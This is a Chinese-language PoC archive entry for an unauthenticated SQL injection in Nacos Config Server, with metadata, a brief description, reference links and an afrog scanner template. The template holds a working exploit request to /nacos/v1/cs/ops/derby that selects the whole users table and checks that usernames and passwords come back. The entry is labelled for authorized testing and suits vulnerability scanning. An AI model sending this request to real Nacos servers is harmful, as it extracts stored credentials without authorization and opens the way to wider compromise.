---
title: 'nacos-config-server-sql-inject: Naocos Config Server SQL injection'
cve: ''
severity: 高危
type: ''
vendor: nacos
product: Nacos Config Server
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nacos-config-server-sql-inject.yaml
biupoc_url: https://poc.biu.life/ti/e559u0ZGZc2RCQJ5tYZH5vaqGEIJlDB9YEGoEBmMAyd8Ccj2UF8CjrW3yNP2YHyHSR3KT0_q1q1-KnkHUwmwZ0pJE96p67IsYBuHbW9a3w
references:
- https://github.com/alibaba/nacos/issues/4463
- https://github.com/alibaba/nacos/issues/8866
- https://cn-sec.com/archives/3221935.html
- https://www.cnblogs.com/Litsasuk/articles/18944631
- https://unsafe.sh/go-166645.html
- https://nvd.nist.gov/vuln/detail/CVE-2021-29442
- https://medium.com/@tvvzvpb186/nacos-admin-interface-rce-sqli-to-full-system-compromise-7510a52c14f0
- https://www.miggo.io/vulnerability-database/cve/CVE-2021-29442
- https://github.com/alibaba/nacos/issues/10613
- https://www.antiy.net/p/nacos-remote-code-execution-vulnerability-risk-advisory/
---

# nacos-config-server-sql-inject: Naocos Config Server SQL injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/e559u0ZGZc2RCQJ5tYZH5vaqGEIJlDB9YEGoEBmMAyd8Ccj2UF8CjrW3yNP2YHyHSR3KT0_q1q1-KnkHUwmwZ0pJE96p67IsYBuHbW9a3w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Nacos Config Server
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Nacos config server中有个接口，没有做任何的鉴权，即可执行sql语句，可以泄漏全部数据

## PoC

```yaml
id: nacos-config-server-sql-inject
#

info:
  name: Naocos Config Server SQL injection
  author: zan8in
  severity: high
  verified: true
  description: |-
    Nacos config server中有个接口，没有做任何的鉴权，即可执行sql语句，可以泄漏全部数据
  reference:
    - https://mp.weixin.qq.com/s/NgWvrN6yW-MAy0Cch4_nAQ
  tags: nacos,sqli
  created: 2023/06/01

rules:
  r0:
    request:
      method: GET
      path: /nacos/v1/cs/ops/derby?sql=select%20*%20from%20users%20
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'"code":') &&
      response.body.bcontains(b'"USERNAME":') &&
      response.body.bcontains(b'"PASSWORD":')
expression: r0()
```

独立文件：[`pocs/2025/2025_nacos-config-server-sql-inject-naocos-config-server-sql-injection.yaml`](../../pocs/2025/2025_nacos-config-server-sql-inject-naocos-config-server-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nacos-config-server-sql-inject.yaml
- https://github.com/alibaba/nacos/issues/4463
- https://github.com/alibaba/nacos/issues/8866
- https://cn-sec.com/archives/3221935.html
- https://www.cnblogs.com/Litsasuk/articles/18944631
- https://unsafe.sh/go-166645.html
- https://nvd.nist.gov/vuln/detail/CVE-2021-29442
- https://medium.com/@tvvzvpb186/nacos-admin-interface-rce-sqli-to-full-system-compromise-7510a52c14f0
- https://www.miggo.io/vulnerability-database/cve/CVE-2021-29442
- https://github.com/alibaba/nacos/issues/10613
- https://www.antiy.net/p/nacos-remote-code-execution-vulnerability-risk-advisory/
